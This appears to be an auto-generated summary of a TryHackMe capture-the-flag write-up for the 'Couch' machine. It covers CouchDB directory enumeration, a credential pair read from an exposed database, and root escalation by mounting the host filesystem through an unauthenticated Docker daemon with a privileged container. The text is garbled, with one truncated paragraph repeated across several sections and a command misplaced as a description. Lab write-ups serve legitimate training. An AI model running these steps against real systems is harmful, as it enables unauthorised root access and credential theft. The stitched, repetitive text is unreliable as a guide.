# Couch

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-69D7203510997507`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: Couch.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Couch.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

found secret, _stats, _logs, _utils and more with status 200 curl -X GET http://127.0.0.1:5984/_all_dbs ==found in {target_ip}:5984/_utils/docs/intro/tour.html== http://{target_ip}:5984/_utils/document.html?secret/a1320dd69fb4570d0a3d26df4e000be7 -> atena:t4qfzcc4qN##

## Concept

found secret, _stats, _logs, _utils and more with status 200 curl -X GET http://127.0.0.1:5984/_all_dbs ==found in {target_ip}:5984/_utils/docs/intro/tour.html== http://{target_ip}:5984/_utils/document.html?secret/a1320dd69fb4570d0a3d26df4e000be7 -> atena:t4qfzcc4qN##

## Objective

Reproduce the documented solution for Couch and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- feroxbuster
- history
- priv esc
- priv esc (command 2)

## Tools

feroxbuster, dirb, curl, docker

## Phases

### analysis: feroxbuster

found secret, _stats, _logs, _utils and more with status 200 curl -X GET http://127.0.0.1:5984/_all_dbs ==found in {target_ip}:5984/_utils/docs/intro/tour.html== http://{target_ip}:5984/_utils/document.html?secret/a1320dd69fb4570d0a3d26df4e000be7 -> atena:t4qfzcc4qN##

```bash
feroxbuster --url http://{target_ip}:5984/ -w /usr/share/wordlists/dirb/common.txt -t 60 -C 404,403
```

### analysis: history

docker -H 127.0.0.1:2375 run --rm -it --privileged --net=host -v /:/mnt alpine

```bash
cat ~/.bash_history
```

**Expected:** netstat -antup

### analysis: priv esc

There is docker running in this host. Lets run the docker docker Scan the machine. How many ports are open?*2* What is the database management system installed on the server?*CouchDB* What port is the database management system running on?*5984* What is the version of the management system installed on the server?*1.6.1* What is the path for the web administration tool for this database management system?*_utils* What is the path to list all databases in the web browser of the database managemen

```bash
docker -H 127.0.0.1:2375 run --rm -it --privileged --net=host -v /:/mnt alpine
```

### analysis: priv esc (command 2)

There is docker running in this host. Lets run the docker docker Scan the machine. How many ports are open?*2* What is the database management system installed on the server?*CouchDB* What port is the database management system running on?*5984* What is the version of the management system installed on the server?*1.6.1* What is the path for the web administration tool for this database management system?*_utils* What is the path to list all databases in the web browser of the database managemen

```bash
find . -name root.txt 2>/dev/null
```

### analysis: priv esc (command 3)

There is docker running in this host. Lets run the docker docker Scan the machine. How many ports are open?*2* What is the database management system installed on the server?*CouchDB* What port is the database management system running on?*5984* What is the version of the management system installed on the server?*1.6.1* What is the path for the web administration tool for this database management system?*_utils* What is the path to list all databases in the web browser of the database managemen

```bash
cat mnt/root/root.txt
```

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `Couch.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Couch.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
